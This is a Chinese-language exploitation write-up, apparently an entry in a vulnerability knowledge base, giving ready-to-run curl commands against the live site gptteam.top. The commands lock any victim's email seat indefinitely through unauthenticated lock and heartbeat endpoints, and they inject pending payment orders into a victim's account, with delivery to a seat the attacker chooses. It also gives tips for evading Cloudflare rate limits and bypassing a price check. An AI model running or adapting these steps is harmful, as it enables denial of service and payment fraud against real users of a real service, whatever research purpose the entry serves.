# gptteam.top 邮箱即身份的写面越权：/shop/locks + /shop/orders

## 0. 适用性与前置条件

指纹（三选一命中即同源）：
- `GET /shop/cars?code=` 返回 `{"cars":[{"team_id":..,"short":{..},"long":{..}}]}`；
- `POST /shop/locks` 非法 body 返回 FastAPI 风格 `{"detail":...}`；
- 响应头含 `server: cloudflare`（前置），且 `/shop/*` 为纯 JSON API。

前置：
1. 一条可出网的出口（直连或代理），全程 `-A "<UA>"`，默认 1 req/2s，遇 429 退避 60s；
2. 目标受害者的邮箱地址（本站身份 = email 字符串，大小写按站点归一化后的形式写，建议统一小写）；
3. 不需要任何账号、lookup_pass 或受害者配合。攻击者会话里的 `shop_holder` 由 `POST /shop/locks` 自动下发（32 字符随机串，HttpOnly/Secure），必须用 `-c/-b` cookie jar 保持。

关键数据结构：
- 锁：以 `email` 为键，字段 `team_id / seat_kind(long|short) / kind=select / expires_in≈59 / order_id=null`；
- 订单：`POST /shop/orders` 返回 `order_url=/shop/orders/<token>`、`out_trade_no`、`pay_url`（支付宝 gateway，`total_amount` 为服务端重算金额）。

## 1. 复现 A：抢占并钉死受害者邮箱的选位（跨身份阻断）

```bash
T=https://gptteam.top
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/126 Safari/537.36"
VICTIM="bg-victim-<ts>@example.net"     # 换成目标受害者邮箱
TS=$(date +%s)

# A 会话：零鉴权为受害者邮箱锁座（同时下发 shop_holder 到 ja.txt）
curl -s -A "$UA" -c ja.txt -X POST "$T/shop/locks" \
  -H 'Content-Type: application/json' \
  -d "{\"team_id\":10,\"seat_kind\":\"long\",\"email\":\"$VICTIM\"}"
# 期望 200
# {"success":true,"lock":{"team_id":10,"seat_kind":"long","kind":"select","expires_in":59,"order_id":null},"seat_type":"standard","days_left":null}

# B 会话（全新 cookie jar）：同一 email 换一个 team 再锁 -> 必须 409
curl -s -A "$UA" -c jb.txt -X POST "$T/shop/locks" \
  -H 'Content-Type: application/json' \
  -d "{\"team_id\":13,\"seat_kind\":\"long\",\"email\":\"$VICTIM\"}"
# 期望 409
# {"detail":"这个邮箱已经在选别的位置了，先等它放开（关掉那边的页面 1 分钟内自动放开）"}

# A 会话心跳：只带 holder，body 空对象，无次数/时长上限
# 在 t=30/60/95s 各打一次，全部应为 alive:true
sleep 30; curl -s -A "$UA" -b ja.txt -X POST "$T/shop/locks/heartbeat" \
  -H 'Content-Type: application/json' -d '{}'
# {"success":true,"alive":true}
sleep 30; curl -s -A "$UA" -b ja.txt -X POST "$T/shop/locks/heartbeat" \
  -H 'Content-Type: application/json' -d '{}'
sleep 35; curl -s -A "$UA" -b ja.txt -X POST "$T/shop/locks/heartbeat" \
  -H 'Content-Type: application/json' -d '{}'

# 同期 B 会话再锁同 email -> 仍 409（证明锁按 email 定位且被 A 钉住）
curl -s -A "$UA" -b jb.txt -X POST "$T/shop/locks" \
  -H 'Content-Type: application/json' \
  -d "{\"team_id\":13,\"seat_kind\":\"long\",\"email\":\"$VICTIM\"}"

# 对照：B 换一个新鲜邮箱 -> 立即 200（排除 IP 配额/限速/库存为空）
curl -s -A "$UA" -b jb.txt -X POST "$T/shop/locks" \
  -H 'Content-Type: application/json' \
  -d "{\"team_id\":13,\"seat_kind\":\"long\",\"email\":\"free-$TS@example.net\"}"
```

判据（四条同时成立才算跨身份阻断成立）：
1. 为任意邮箱锁座返回 200，且响应体不含任何身份校验字段；
2. 同一 email 的第二个独立会话返回 409，文案指向「这个邮箱已经在选别的位置了」→ 锁以 email 为键；
3. `heartbeat` 在超过 `expires_in`（59s）后仍返回 `alive:true`，且反复调用始终 200；
4. 同会话换新鲜邮箱立即 200 → 排除 IP 并发上限（本站单 IP 并发锁上限 5，第 6 个是「这个网络下同时在选位置的人太多」，措辞不同，别混）。

效果：受害者本人（无论换浏览器/换网络）对该邮箱锁位恒 409，无法下单，直到攻击者停止心跳且释放锁。

## 2. 复现 B：向他人身份注入待付款订单

```bash
T=https://gptteam.top
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/126 Safari/537.36"
VICTIM="test123@example.com"      # 受害者在站点上的身份邮箱

# 必须先用同一 jar 为同一 email 锁座，订单创建依赖该 select 锁
curl -s -A "$UA" -c jc.txt -X POST "$T/shop/locks" \
  -H 'Content-Type: application/json' \
  -d "{\"team_id\":9,\"seat_kind\":\"long\",\"email\":\"$VICTIM\"}"

# 零鉴权下单：team_id 与 seat_kind 就是「付款后交付到哪」的攻击者选择
curl -s -A "$UA" -b jc.txt -X POST "$T/shop/orders" \
  -H 'Content-Type: application/json' \
  -d "{\"team_id\":9,\"seat_kind\":\"long\",\"email\":\"$VICTIM\",\"months\":1,\"tax_included\":false,\"invoice\":null}"
# 期望 200
# {"success":true,"order_url":"/shop/orders/<TOKEN>","out_trade_no":"T2026....",
#  "pay_url":"https://openapi.alipay.com/gateway.do?app_id=<APPID>&method=alipay.trade.page.pay&...total_amount=130.00..."}
```

含税/发票场景把 `tax_included` 改 `true`，`invoice` 传 `{"title":"<抬头>","tax_no":"<税号>","email":"<收票邮箱>"}`（该写面同样不校验 token 归属，见 kb 条目 596/614）。

## 3. 受害者视角确认（关键判据：注入单混入真实订单列表）

受害者用自己的凭据（`lookup_pass`，由 `/warranty/captcha` + `/warranty/check` 自助取得）查询：

```bash
curl -s -A "$UA" -b victim_lookup.txt \
  "https://gptteam.top/shop/my-orders?email=test123@example.com"
```

响应里注入单与受害者真实单并列，且没有任何「非本人创建」标记：

```json
{"success":true,"orders":[
 {"order_id":164,"what":"长期位 1 个月","amount":"130.00","stage":"pending","has_proof_code":true,"paid":false},
 {"order_id":76,"what":"短期位 2 天","amount":"8.67","stage":"closed","paid":false}
]}
```

判据：`stage=pending`、金额与 `pay_url` 的 `total_amount` 一致、`has_proof_code=true`（会触发站点自带的续费防滥用证明门，进一步诱导受害者去付款/验证）。受害者付款后，座位按注入时指定的 `team_id/seat_kind` 交付 → 他人出钱、攻击者/指定 team 收座。

## 4. 清理（务必执行，避免留痕和真实资损）

```bash
# 取消注入单，座位释放
curl -s -A "$UA" -X POST "$T/shop/orders/<TOKEN>/close" \
  -H 'Content-Type: application/json' -d '{}'
# {"success":true,"message":"已取消","order":{"stage":"closed","can_pay":false,...}}
```

锁不需要显式释放：停掉心跳后约 59s 自动过期；也可用原始 holder 会话 `POST /shop/locks/release`（若站点提供）或直接丢弃 `ja.txt`。

## 5. 判据速查表

| 观察点 | 越权成立 | 排除项 |
|---|---|---|
| POST /shop/locks 任意 email | 200 + `expires_in:59` | 401/403 说明该校验已修 |
| 同 email 第二个会话 | 409「这个邮箱已经在选别的位置了」 | 200 说明锁不按 email（换别的键） |
| heartbeat t>59s | 200 `alive:true` | 404/410 说明有硬超时 |
| 换新鲜 email | 200 | 409「这个网络下同时在选位置的人太多」= IP 配额，不是本条 |
| POST /shop/orders 任意 email | 200 + token + pay_url | 400「先选座」= 缺同会话锁或 email 不一致 |
| 受害者 my-orders | 注入单 pending 与真实单并列 | 不出现 = 订单查询按 holder 而非 email |

## 6. 失败时的常见原因

1. **429/403（Cloudflare）**：1 req/2s 不够就 1 req/5s，带完整浏览器 UA 与 `Accept: application/json`，必要时换出口；不要并发轰炸心跳，单线程定时即可。
2. **heartbeat 返回 400/404**：cookie jar 丢了 `shop_holder`，或用了另一个 jar。锁和心跳必须同一 holder。
3. **锁 400/409「库存不足」**：`team_id` 不存在、该 `seat_kind` 已售罄或状态非 `selectable`。先 `GET /shop/cars?code=` 看 `short/long` 的 `selectable` 与 `status`。
4. **下单 400「先选座」**：必须先 `POST /shop/locks` 且 email 完全一致（大小写/空白都算不同键），再用同一 jar 下单。
5. **下单 400「价格变了」**：省略 `expected_amount` 即可跳过该校验（见 kb 条目 594）；带错值反而被拦。
6. **受害者 my-orders 看不到注入单**：确认查询邮箱与注入 email 字面一致；`lookup_pass` 必须由 `/warranty/check` 对该邮箱签发，且会话未被 429 打断。
7. **邮箱被站点归一化**：Gmail 的 `+tag`、大小写、前后空格可能被规范化。先用一次锁座试探，再以服务端回显为准固定写法。

## 7. 与既有条目的关系

- kb 587：`/shop/locks` 未授权锁座 + heartbeat 无限续期，落点是「多 IP 放大占死库存」的资源耗尽型 DoS；
- 本条目：同一对接口，落点是「按 email 精确锁定指定受害者」+「向他人身份注入订单」的跨身份写与资损链，多了 `POST /shop/orders` 写面和受害者视角确认、攻击者指定交付 team 的资损路径。两条互补，不是重复。
- 订单 token 侧的无鉴权读/关/发票见 kb 595/596/612/614。